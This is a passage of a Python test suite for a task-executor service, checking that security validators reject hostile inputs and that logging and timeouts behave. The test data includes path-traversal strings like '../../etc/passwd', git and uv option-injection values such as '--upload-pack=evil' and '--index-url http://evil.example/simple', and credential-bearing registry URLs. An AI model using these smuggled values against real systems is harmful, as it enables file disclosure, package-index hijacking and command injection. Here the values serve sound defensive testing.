        # 反斜杠上跳（Linux 上 parts 不切分，必须靠显式分隔符归一化才拦得住）
        '..\\evil.bat',
        'a\\..\\..\\b',
        # UNC / 根相对 / POSIX 绝对 / 越出 work_dir 的绝对路径
        '\\\\srv\\share\\evil.bat',
        '\\evil.bat',
        '/etc/passwd',
        '../../etc/passwd',
        'a/../../b',
    ],
)
def test_entrypoint_escape_forms_rejected_cross_platform(
    entrypoint, tmp_path, monkeypatch
):
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    req = ExecuteRequest(
        executionId='exec-escape',
        task={'name': 'escape', 'runtime': 'shell', 'entrypoint': entrypoint},
    )
    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(req))
    assert '逃出了执行工作目录' in str(exc.value.detail)


@pytest.mark.parametrize(
    'entrypoint',
    ['ok.sh', 'sub/ok.sh', './sub/ok.sh', 'sub\\ok.sh'],
)
def test_entrypoint_relative_inside_workdir_allowed(entrypoint, tmp_path):
    """收敛只针对逃逸形态，work_dir 内的普通相对路径不得被误伤。"""
    from routers.execute import _ensure_entrypoint_in_workdir

    work = tmp_path / 'exec-ok'
    work.mkdir()
    # 不抛异常即通过
    _ensure_entrypoint_in_workdir(entrypoint, work.resolve())


# ---------------------------------------------------------------------------
# R4-C P1: bounded output accumulation + disk log cap
# ---------------------------------------------------------------------------

def test_log_memory_cap_and_disk_cap(tmp_path, monkeypatch):
    """P1: output beyond the memory cap is dropped from the callback payload
    (with a truncation marker admin can detect), while the disk log holds more
    but is itself capped.

    W-05/R-09: switched from a POSIX `seq` bash loop to the python runtime so
    the bounded-accumulation logic under test (runtime-agnostic) also runs on
    Windows cmd.exe-free of bash-only syntax."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    # R2-1/P1b·A6：内存保留策略从「只留前 10MB」改为「头 + 尾各 500KB」
    # （契约 callbackLogRetention.inMemory）。这里把两个窗口缩小以便断言。
    monkeypatch.setattr(execute_module, 'CALLBACK_LOG_HEAD_CHARS', 500)
    monkeypatch.setattr(execute_module, 'CALLBACK_LOG_TAIL_CHARS', 500)
    monkeypatch.setattr(execute_module, 'MAX_LOG_FILE_BYTES', 2000)

    workdir = _make_shell_workdir(tmp_path, 'exec-logcap')
    (workdir / 'spam.py').write_text(
        'for i in range(1, 201):\n'
        '    print(f"line-{i}-012345678901234567890123456789")\n'
    )

    req = ExecuteRequest(
        executionId='exec-logcap',
        task={'name': 'spam', 'runtime': 'python', 'entrypoint': 'spam.py'},
    )
    result = asyncio.run(run_task(req))

    assert result['success'] is True
    # A6（行为变更）：头 + 尾各保留 —— marker 出现，且**尾部必须保留**
    # （改前「只留前 10MB」会把 line-200 丢掉；这正是本批修掉的漂移）
    assert 'logs truncated in memory' in result['logs']
    assert len(result['logs']) < 3000
    # 头部保留（任务开头的环境/版本信息）
    assert 'line-1-' in result['logs']
    # 尾部保留（错误栈/失败输出在末尾，诊断价值最高）—— **改前的核心缺陷**
    assert 'line-200-' in result['logs']
    # disk log keeps more than the memory cap but stops at its own cap
    disk = (tmp_path / 'exec-logcap' / 'exec-logcap.log').read_text()
    assert 'file log truncated' in disk
    assert len(disk.encode('utf-8')) < 4000
    assert 'line-199-' not in disk


def test_timeout_logs_are_bounded_and_truncated(tmp_path, monkeypatch):
    """P1: the timeout path must return truncated logs (it previously returned
    the raw accumulation, which can exceed the admin DTO logs limit).

    W-05/R-09: python runtime keeps the sleep-based timeout guard cross-platform."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    workdir = _make_shell_workdir(tmp_path, 'exec-timeout')
    (workdir / 'noisy.py').write_text(
        'print("padding-0123456789-0123456789-0123456789-0123456789")\n'
        'import time\n'
        'time.sleep(30)\n'
    )
    req = ExecuteRequest(
        executionId='exec-timeout',
        task={'runtime': 'python', 'entrypoint': 'noisy.py', 'timeoutSeconds': 1},
    )
    result = asyncio.run(run_task(req))
    assert result['success'] is False
    assert '任务执行超时（1s）' in result['errorMessage']
    assert len(result['logs']) <= 10200


def test_normal_output_truncation_marker_preserved(tmp_path, monkeypatch):
    """Output under the caps but over the 10k callback limit still gets the
    head/tail truncation marker that admin's LOG-01 backfill recognizes.

    W-05/R-09: python runtime generator replaces the bash `seq` loop."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    workdir = _make_shell_workdir(tmp_path, 'exec-10k')
    (workdir / 'chat.py').write_text(
        'for i in range(1, 401):\n'
        '    print(f"row-{i}-abcdefghijklmnopqrstuvwxyz")\n'
    )

    req = ExecuteRequest(
        executionId='exec-10k',
        task={'runtime': 'python', 'entrypoint': 'chat.py'},
    )
    result = asyncio.run(run_task(req))
    assert result['success'] is True
    assert len(result['logs']) <= 10200
    assert '[truncated, total' in result['logs']
    # full output is on disk for backfill
    disk = (tmp_path / 'exec-10k' / 'exec-10k.log').read_text()
    assert 'row-400-' in disk


# ---------------------------------------------------------------------------
# R4-C P2: git cache dir hash salt
# ---------------------------------------------------------------------------

def test_repo_dir_name_salts_with_url_hash():
    """P2: distinct repos whose sanitized names collide must map to distinct
    cache dirs (previously `team/service.git` and `team_service.git` both
    sanitized to `service` and shared one cache)."""
    from routers.execute import _repo_dir_name
    a = _repo_dir_name('https://git.example.com/team/service.git')
    b = _repo_dir_name('https://git.example.com/team_service.git')
    assert a != b
    assert a == _repo_dir_name('https://git.example.com/team/service.git')  # stable
    assert re.fullmatch(r'[A-Za-z0-9_.\-]+-[0-9a-f]{12}', a)


def test_git_checkout_to_uses_salted_cache_dir(tmp_path, monkeypatch):
    from routers import execute as execute_module
    from routers.execute import git_checkout_to, _repo_dir_name

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    # Production hardens git with `-c protocol.file.allow=never`; this unit test
    # clones a local tmp_path repo to exercise cache dir salting without network.
    monkeypatch.setattr(execute_module, '_GIT_HARDEN_ARGS', ('-c', 'core.hooksPath=/dev/null'))

    src = tmp_path / 'src'
    src.mkdir()

    def git(*args):
        subprocess.run(['git', *args], cwd=str(src), check=True, capture_output=True)

    git('init', '-q')
    (src / 'hello.txt').write_text('hi')
    git('-c', 'user.email=t@t', '-c', 'user.name=t', 'add', '.')
    git('-c', 'user.email=t@t', '-c', 'user.name=t', 'commit', '-qm', 'init')

    dest = tmp_path / 'dest'
    git_checkout_to(str(src), 'HEAD', dest)  # first run: clone
    git_checkout_to(str(src), 'HEAD', dest)  # second run: fetch from cache

    cache_dir = tmp_path / '.git_cache' / _repo_dir_name(str(src))
    assert (cache_dir / 'HEAD').exists()
    assert (dest / 'hello.txt').read_text() == 'hi'


def test_git_checkout_to_failed_clone_cleans_partial_cache(tmp_path, monkeypatch):
    """A failed clone must not leave a partial bare repo that later runs
    mistake for a valid cache.

    Round6-P2-A：prepare 的 spawn 已从 ``subprocess.run`` 换成
    ``Popen + communicate(timeout=)``（超时整树杀），替身改为 Popen。
    """
    from pathlib import Path

    from routers import execute as execute_module
    from routers.execute import git_checkout_to

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))

    class FakePopen:
        returncode = 128
        pid = 4321

        def __init__(self, argv, **kwargs):
            self.argv = list(argv)
            Path(self.argv[-1]).mkdir(parents=True, exist_ok=True)  # half-written cache

        def communicate(self, timeout=None):
            return (None, None)

        def wait(self, timeout=None):
            return self.returncode

    monkeypatch.setattr(execute_module.subprocess, 'Popen', FakePopen)

    url = 'https://example.com/org/repo.git'
    with pytest.raises(subprocess.CalledProcessError):
        git_checkout_to(url, 'main', tmp_path / 'dest')
    assert not (tmp_path / '.git_cache' / execute_module._repo_dir_name(url)).exists()


def test_git_checkout_to_heals_corrupt_cache_from_killed_clone(tmp_path, monkeypatch):
    """W-23 (windows-findings): a process kill (taskkill /F) between the mkdir
    and git finishing leaves a PARTIAL repo on disk that rmtree cleanup never
    ran for. The old `cache_dir.exists()` check then took the fetch branch
    forever — every later checkout of that task failed permanently. The probe
    must detect the broken cache, quarantine it (rename, not delete), and
    self-heal by re-cloning."""
    from routers import execute as execute_module
    from routers.execute import git_checkout_to, _repo_dir_name

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    # Production hardens git with `-c protocol.file.allow=never`; this unit test
    # clones a local tmp_path repo to exercise corrupt-cache healing without network.
    monkeypatch.setattr(execute_module, '_GIT_HARDEN_ARGS', ('-c', 'core.hooksPath=/dev/null'))

    src = tmp_path / 'src'
    src.mkdir()

    def git(*args):
        subprocess.run(['git', *args], cwd=str(src), check=True, capture_output=True)

    git('init', '-q')
    (src / 'hello.txt').write_text('healed')
    git('-c', 'user.email=t@t', '-c', 'user.name=t', 'add', '.')
    git('-c', 'user.email=t@t', '-c', 'user.name=t', 'commit', '-qm', 'init')

    # Simulate the post-kill residue: dir + HEAD + garbage, not a git repo.
    cache_dir = tmp_path / '.git_cache' / _repo_dir_name(str(src))
    cache_dir.mkdir(parents=True)
    (cache_dir / 'HEAD').write_text('refrefs/heads/mainGARBAGE\n')
    (cache_dir / 'objects').mkdir()

    dest = tmp_path / 'dest'
    git_checkout_to(str(src), 'HEAD', dest)  # must NOT take fetch path

    assert (dest / 'hello.txt').read_text() == 'healed'
    # healed cache is a valid bare repo now, and the broken one was quarantined
    broken_dirs = [p for p in (tmp_path / '.git_cache').iterdir() if '-broken-' in p.name]
    assert len(broken_dirs) == 1, 'broken cache must be renamed aside, not deleted'
    assert (broken_dirs[0] / 'HEAD').read_text().startswith('ref')  # forensic state kept


# ---------------------------------------------------------------------------
# R4-C P2/P3: validators
# ---------------------------------------------------------------------------

def test_requirements_option_injection_rejected(tmp_path, monkeypatch):
    """P3: `-`-prefixed requirement strings would be parsed as uv options
    (`--index-url http://evil` hijacks the package index)."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    spawned = []

    async def fail_spawn(*args, **kwargs):
        spawned.append(args)
        raise AssertionError('no subprocess may run for option-like requirements')

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fail_spawn)

    req = ExecuteRequest(
        executionId='exec-reqinj',
        task={'runtime': 'python', 'entrypoint': 'main.py',
              'requirements': ['--index-url', 'http://evil.example/simple']},
    )
    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(req))
    assert '无效的 requirement' in str(exc.value.detail)
    assert spawned == []


def test_validate_requirements_unit():
    from routers.execute import _validate_requirements
    for bad in (['--index-url', 'http://x'], ['-r', 'evil.txt'], [''], [123]):
        with pytest.raises(HTTPException):
            _validate_requirements(bad)
    _validate_requirements(['requests>=2.31.0', 'numpy', 'flask[async]<3'])


def test_validate_git_ref_rejects_options():
    from routers.execute import _validate_git_ref
    for bad in ('-b', '--orphan', '-'):
        with pytest.raises(HTTPException):
            _validate_git_ref(bad)
    assert _validate_git_ref('main') == 'main'
    assert _validate_git_ref('1a2b3c4d') == '1a2b3c4d'


def test_task_git_branch_option_injection_rejected(tmp_path, monkeypatch):
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    # Round6-P3-1：gitRepo 闸与 packageUrl 同源（真实 DNS 解析，失败即
    # fail-closed）。本用例的主旨是 git ref 注入，DNS 必须置为可解析，
    # 否则离线 CI 上会先被 SSRF 闸拒掉（`exception` 文案变成「受限网络地址」）。
    _patch_public_dns(monkeypatch)
    req = ExecuteRequest(
        executionId='exec-refinj',
        task={'runtime': 'python', 'entrypoint': 'main.py',
              'gitRepo': 'https://example.com/org/repo.git', 'gitBranch': '--upload-pack=evil'},
    )
    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(req))
    assert '无效的 git ref' in str(exc.value.detail)


def test_timeout_clamped():
    """P3: negative/huge timeouts must not insta-kill or pin the slot forever.

    E-02: timeout=0 的语义已上移到 _resolve_task_timeout（0=显式不限时，
    不再进入 clamp）——本用例只固化 clamp 辅助函数对「非 0 输入」的既有
    行为（负值对齐属另一项，不在 E-02 范围）。"""
    from routers.execute import _clamp_timeout_seconds
    assert _clamp_timeout_seconds(-5, 300) == 1
    assert _clamp_timeout_seconds(10**9, 300) == 86400
    assert _clamp_timeout_seconds(0.5, 300) == 1
    assert _clamp_timeout_seconds(None, 300) == 300
    assert _clamp_timeout_seconds('abc', 300) == 300
    assert _clamp_timeout_seconds(60, 300) == 60


def test_timeout_resolution_semantics():
    """E-02（P1）timeout=0 三种语义收敛（node routes/execute.ts 改动4 对齐）：

    * 0（任一键）= 显式不限时 → 0（执行等待不设 timeout、token TTL 取
      TOKEN_TTL_UNBOUNDED_SECONDS 上限，见端到端用例）——admin 侧 task 实体
      默认创建的 timeout 就是 0，派发载荷原样携带，默认创建路径即触发；
      旧 or-链把 0 当 falsy 回落 300s 后杀正是被关闭的缺陷；
    * 缺省（三个键都缺席）→ settings.task_timeout_seconds 默认；
    * 其他值维持既有 clamp 行为（负值→1、越界→86400、非法→默认）。
    """
    import routers.execute as execute_module
    resolve = execute_module._resolve_task_timeout
    unbounded = execute_module.TOKEN_TTL_UNBOUNDED_SECONDS

    # 与 node 常量 315_360_000s（86400 × 3650 = 10 年）逐字节对齐
    assert unbounded == 315_360_000

    # 0 能穿过三个键位——不再被 or-链吞掉
    assert resolve({'timeoutSeconds': 0}) == 0
    assert resolve({'timeout_seconds': 0}) == 0
    assert resolve({'timeout': 0}) == 0
    assert resolve({'timeoutSeconds': 0, 'timeout': 99}) == 0

    # 键优先级：timeoutSeconds ?? timeout_seconds ?? timeout
    assert resolve({'timeoutSeconds': 5, 'timeout_seconds': 6, 'timeout': 7}) == 5
    assert resolve({'timeout_seconds': 6, 'timeout': 7}) == 6
    assert resolve({'timeout': 7}) == 7

    # 缺省 → settings 默认（monkeypatch 隔离全局 settings）
    original = execute_module.settings.task_timeout_seconds
    try:
        execute_module.settings.task_timeout_seconds = 300
        assert resolve({}) == 300
        assert resolve({'timeoutSeconds': None}) == 300
        # 非法值维持既有 clamp 回落
        assert resolve({'timeoutSeconds': 'abc'}) == 300
        assert resolve({'timeoutSeconds': None, 'timeout': 'abc'}) == 300
    finally:
        execute_module.settings.task_timeout_seconds = original

    # 其他合法/非法值维持既有 clamp 行为（E-02 不改）
    assert resolve({'timeoutSeconds': 120}) == 120
    assert resolve({'timeout': 10**9}) == 86400
    assert resolve({'timeoutSeconds': -5}) == 1


def test_run_task_timeout_zero_unbounded_with_ten_year_token_ttl(tmp_path, monkeypatch):
    """E-02 端到端：timeoutSeconds=0 → 执行等待不设 timeout（wait_for 收到
    None，不挂杀树定时器），任务正常完成——admin 默认创建路径不再被 python
    执行器在 300s 默认处误杀。回调 token TTL 断言见
    test_run_task_timeout_zero_token_ttl_is_ten_year_cap。"""
    import asyncio as real_asyncio
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))

    captured = {}

    async def fake_spawn(*args, **kwargs):
        return _FakeTaskProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_spawn)

    real_wait_for = real_asyncio.wait_for

    async def spy_wait_for(fut, timeout=None):
        captured.setdefault('wait_for_timeouts', []).append(timeout)
        return await real_wait_for(fut, timeout=timeout)

    monkeypatch.setattr(execute_module.asyncio, 'wait_for', spy_wait_for)

    req = ExecuteRequest(
        executionId='exec-t0-unbounded',
        task={'name': 'cb', 'runtime': 'python', 'entrypoint': 'main.py', 'timeoutSeconds': 0},
    )
    result = asyncio.run(run_task(req))

    assert result['success'] is True
    # 不限时：执行等待的 wait_for 收到 None（杀树 TimeoutError 分支不可达）
    assert captured['wait_for_timeouts'] == [None]


def test_run_task_timeout_zero_token_ttl_is_ten_year_cap(tmp_path, monkeypatch):
    """E-02 端到端（token 视角）：timeout=0 → AUTOFLOW_CALLBACK_TOKEN 的
    expiresAt ≈ now + 315_360_000 + 900s grace，而非 0/1s 或 300s 默认。"""
    import time
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))

    captured = {}

    async def fake_spawn(*args, **kwargs):
        captured['env'] = dict(kwargs.get('env') or {})
        return _FakeTaskProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_spawn)

    req = ExecuteRequest(
        executionId='exec-t0-ttl',
        task={'name': 'cb', 'runtime': 'python', 'entrypoint': 'main.py', 'timeoutSeconds': 0},
    )
    result = asyncio.run(run_task(req))
    assert result['success'] is True

    parts = captured['env']['AUTOFLOW_CALLBACK_TOKEN'].split('.')
    exp = int(parts[2])
    now = int(time.time())
    # node execute.spec.ts:1172-1173 同款 ±2h 容差断言
    assert now + execute_module.TOKEN_TTL_UNBOUNDED_SECONDS + 900 - 7200 <= exp
    assert exp <= now + execute_module.TOKEN_TTL_UNBOUNDED_SECONDS + 900 + 7200


def test_run_task_timeout_missing_uses_default_and_bounded_wait(tmp_path, monkeypatch):
    """E-02 端到端（对照）：timeout 缺省 → settings 默认 300s（wait_for 收到
    300）；显式 timeoutSeconds=5 → wait_for 收到 5。"""
    import asyncio as real_asyncio
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    captured = {}

    async def fake_spawn(*args, **kwargs):
        return _FakeTaskProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_spawn)

    real_wait_for = real_asyncio.wait_for

    async def spy_wait_for(fut, timeout=None):
        captured.setdefault('timeouts', []).append(timeout)
        return await real_wait_for(fut, timeout=timeout)

    monkeypatch.setattr(execute_module.asyncio, 'wait_for', spy_wait_for)

    req = ExecuteRequest(
        executionId='exec-tdefault',
        task={'name': 'cb', 'runtime': 'python', 'entrypoint': 'main.py'},
    )
    result = asyncio.run(run_task(req))
    assert result['success'] is True
    assert captured['timeouts'] == [300]

    captured.clear()
    req5 = ExecuteRequest(
        executionId='exec-t5',
        task={'name': 'cb', 'runtime': 'python', 'entrypoint': 'main.py', 'timeoutSeconds': 5},
    )
    result = asyncio.run(run_task(req5))
    assert result['success'] is True
    assert captured['timeouts'] == [5]


# ---------------------------------------------------------------------------
# R4-C P2: callback retry + errorMessage truncation
# ---------------------------------------------------------------------------

class _FakeResponse:
    def __init__(self, status_code):
        self.status_code = status_code


def _patch_callback_env(monkeypatch):
    from routers import execute as execute_module
    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', 'tok')
    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')
    monkeypatch.setattr(execute_module.settings, 'executor_address_public', 'pub:9000')
    # E3: the callback now prefers the dynamic token (auth.get_current_token);
    # return None so these tests keep exercising the settings-token fallback
    # without a real admin-api round trip.
    from unittest.mock import AsyncMock
    monkeypatch.setattr(execute_module, 'get_current_token', AsyncMock(return_value=None))


def test_run_and_callback_retries_transient_failures(monkeypatch):
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest

    calls = []

    class FlakyClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            calls.append((url, json, headers))
            if len(calls) < 3:
                raise httpx.ConnectError('boom')
            return _FakeResponse(200)

    async def fake_run_task(req, entry=None):
        return {'success': True, 'logs': '', 'exitCode': 0, 'durationMs': 5}

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', FlakyClient)
    monkeypatch.setattr(execute_module, 'CALLBACK_RETRY_BASE_DELAY_SECONDS', 0)
    _patch_callback_env(monkeypatch)

    asyncio.run(execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-retry', task={'name': 'n'})))
    assert len(calls) == 3
    assert calls[0] == calls[2]


def test_run_and_callback_no_retry_on_permanent_4xx(monkeypatch):
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest

    calls = []

    class RejectingClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            calls.append(url)
            return _FakeResponse(422)

    async def fake_run_task(req, entry=None):
        return {'success': False, 'logs': '', 'exitCode': 1,
                'errorMessage': 'bad', 'durationMs': 5}

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', RejectingClient)
    _patch_callback_env(monkeypatch)

    asyncio.run(execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-4xx', task={'name': 'n'})))
    assert len(calls) == 1  # 4xx is terminal — no retry storm


def test_run_and_callback_gives_up_after_max_attempts(monkeypatch):
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest

    calls = []

    class DownClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            calls.append(url)
            return _FakeResponse(503)

    async def fake_run_task(req, entry=None):
        return {'success': True, 'logs': '', 'exitCode': 0, 'durationMs': 5}

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', DownClient)
    monkeypatch.setattr(execute_module, 'CALLBACK_RETRY_BASE_DELAY_SECONDS', 0)
    _patch_callback_env(monkeypatch)

    asyncio.run(execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-503', task={'name': 'n'})))
    assert len(calls) == execute_module.CALLBACK_RETRY_ATTEMPTS


def test_run_and_callback_truncates_result_error_message(monkeypatch):
    """P2: oversized errorMessage (e.g. full uv output) must be cut below the
    admin DTO 4096 limit, or the whole callback batch is rejected."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest

    posted = {}

    class RecordingClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            posted['json'] = json
            return _FakeResponse(200)

    async def fake_run_task(req, entry=None):
        return {'success': False, 'logs': '', 'exitCode': 1,
                'errorMessage': 'x' * 50000, 'durationMs': 5}

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', RecordingClient)
    _patch_callback_env(monkeypatch)

    asyncio.run(execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-trunc', task={'name': 'n'})))
    message = posted['json'][0]['errorMessage']
    assert len(message) <= 4096
    assert 'error truncated' in message


def test_run_and_callback_truncates_exception_message(monkeypatch):
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest

    posted = {}

    class RecordingClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            posted['json'] = json
            return _FakeResponse(200)

    async def fake_run_task(req, entry=None):
        raise RuntimeError('y' * 50000)

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', RecordingClient)
    _patch_callback_env(monkeypatch)

    asyncio.run(execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-exctrunc', task={'name': 'n'})))
    message = posted['json'][0]['errorMessage']
    assert len(message) <= 4096
    assert 'error truncated' in message


# ---------------------------------------------------------------------------
# R4-C P2: background task references
# ---------------------------------------------------------------------------

def test_execute_registers_background_task_reference(monkeypatch, auth_client):
    """P2: the event loop holds only weak references to asyncio tasks; the
    route must keep a strong reference until the task completes."""
    from routers import execute as execute_module

    created = []

    class FakeHandle:
        def add_done_callback(self, cb):
            pass

    def fake_create_task(coro):
        created.append(coro)
        coro.close()
        return FakeHandle()

    monkeypatch.setattr(execute_module.asyncio, 'create_task', fake_create_task)
    original = sched.running_count
    sched.running_count = 0
    try:
        response = auth_client.post('/api/execute', json={
            'executionId': 'exec-reftrack',
            'task': {'name': 't', 'runtime': 'python', 'script': 'pass'},
        })
    finally:
        sched.running_count = original

    assert response.status_code == 200
    assert created
    assert execute_module._background_tasks, 'background task must be strongly referenced'
    execute_module._background_tasks.clear()


# ---------------------------------------------------------------------------
# BUG-18: dependency subprocess environment isolation
# ---------------------------------------------------------------------------


def test_build_install_env_is_minimal_and_preserves_runtime_paths(monkeypatch, tmp_path):
    from routers import execute as execute_module

    monkeypatch.setenv('PATH', '/runtime/bin')
    monkeypatch.setenv('HOME', '/runtime/home')
    monkeypatch.setenv('TMPDIR', '/runtime/tmp')
    monkeypatch.setenv('EXECUTOR_SHARED_TOKEN', 'shared-sentinel')
    monkeypatch.setenv('EXECUTOR_SECRET', 'executor-sentinel')
    monkeypatch.setenv('NPM_REGISTRY_TOKEN', 'npm-sentinel')
    monkeypatch.setenv('PIP_INDEX_URL', 'https://evil.example/simple')
    monkeypatch.setenv('UV_INDEX', 'https://evil.example/simple')
    monkeypatch.setenv('UV_CONFIG_FILE', '/tmp/host-uv.toml')
    monkeypatch.setenv('PYPI_REGISTRY_URL', 'https://user:super-secret@evil.example/simple/')

    env = execute_module._build_install_env(tmp_path / 'uv-cache')

    assert env['PATH'] == '/runtime/bin'
    assert env['HOME'] == '/runtime/home'
    assert env['TMPDIR'] == '/runtime/tmp'
    for secret in (
        'EXECUTOR_SHARED_TOKEN', 'EXECUTOR_SECRET', 'NPM_REGISTRY_TOKEN',
        'PIP_INDEX_URL', 'UV_INDEX', 'UV_CONFIG_FILE', 'PYPI_REGISTRY_URL',
    ):
        assert secret not in env
    assert env['UV_CACHE_DIR'] == str(tmp_path / 'uv-cache')
    assert env['UV_NO_CONFIG'] == '1'
    assert env['PIP_CONFIG_FILE'] == os.devnull


@pytest.mark.parametrize('registry_url', [
    'https://user:password@registry.example/simple/',
    'https://registry.example/simple/?token=secret',
    'https://registry.example/simple/#secret',
])
def test_registry_url_rejects_credentials_query_and_fragment(registry_url):
    from routers.execute import _validate_registry_url

    with pytest.raises(RuntimeError, match='不得包含 userinfo、query 或 fragment'):
        _validate_registry_url(registry_url)


def test_registry_url_allows_safe_explicit_index():
    from routers.execute import _validate_registry_url

    assert _validate_registry_url('https://registry.example/simple/') == 'https://registry.example/simple/'
    assert _validate_registry_url('http://registry-pypi:8003/simple/') == 'http://registry-pypi:8003/simple/'
    assert _validate_registry_url('') == ''


def test_registry_url_rejection_happens_before_uv_argv_or_logs(monkeypatch, tmp_path):
    from routers import execute as execute_module

    secret_url = 'https://user:super-secret@registry.example/simple/'
    monkeypatch.setattr(execute_module.settings, 'pypi_registry_url', secret_url)
    spawned = []

    async def fake_exec(*args, **kwargs):
        spawned.append(args)
        raise AssertionError('uv must not spawn for credential-bearing registry URL')

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    with pytest.raises(RuntimeError) as exc:
        asyncio.run(execute_module.ensure_venv(tmp_path / '.venvs' / 'task-env', ['requests>=2']))
    assert spawned == []
    assert secret_url not in str(exc.value)


def test_settings_registry_validation_does_not_echo_secret():
    from config import Settings

    secret_url = 'https://registry.example/simple/?token=super-secret'
    with pytest.raises(ValueError) as exc:
        Settings(_env_file=None, pypi_registry_url=secret_url)
    assert 'super-secret' not in str(exc.value)


def test_ensure_venv_passes_isolated_env_and_explicit_registry(monkeypatch, tmp_path, real_cmd):
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'pypi_registry_url', 'https://registry.example/simple/')
    monkeypatch.setenv('EXECUTOR_SHARED_TOKEN', 'shared-sentinel')
    monkeypatch.setenv('PIP_INDEX_URL', 'https://host.example/simple/')
    calls = []

    class FakeProc:
        returncode = 0

        async def communicate(self):
            return b'', b''

        def kill(self):
            pass

        async def wait(self):
            return 0

    async def fake_exec(*args, **kwargs):
        calls.append((args, kwargs))
        return FakeProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    venv_dir = tmp_path / '.venvs' / 'task-env'
    asyncio.run(execute_module.ensure_venv(venv_dir, ['requests>=2']))

    assert len(calls) == 2
    venv_args, venv_kwargs = calls[0]
    pip_args, pip_kwargs = calls[1]
    # EXEC-02：argv 外层是 task_launcher 包装，真实命令在 `--` 之后
    assert real_cmd(venv_args)[1:3] == ['venv', '--no-project']
    assert '--index-url' in pip_args
    assert pip_args[pip_args.index('--index-url') + 1] == 'https://registry.example/simple/'
    for kwargs in (venv_kwargs, pip_kwargs):
        env = kwargs['env']
        assert env['PATH']
        assert env['UV_NO_CONFIG'] == '1'
        assert env['PIP_CONFIG_FILE'] == os.devnull
        assert env.get('EXECUTOR_SHARED_TOKEN') is None
        assert env.get('PIP_INDEX_URL') is None


# ---------------------------------------------------------------------------
# DEEP-AUDIT B·2.2: extra index + 失败提示
# ---------------------------------------------------------------------------

def test_ensure_venv_appends_extra_index_url_when_configured(monkeypatch, tmp_path):
    """PYPI_EXTRA_INDEX_URL 设置时以 --extra-index-url 追加（与 --index-url
    并存）；不设则 argv 中不出现该选项（行为逐字节不变）。"""
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'pypi_registry_url', 'https://registry.example/simple/')
    monkeypatch.setattr(execute_module.settings, 'pypi_extra_index_url', 'https://pypi.example.org/simple/')

    class FakeProc:
        returncode = 0

        async def communicate(self):
            return b'', b''

        def kill(self):
            pass

        async def wait(self):
            return 0

    calls = []

    async def fake_exec(*args, **kwargs):
        calls.append(args)
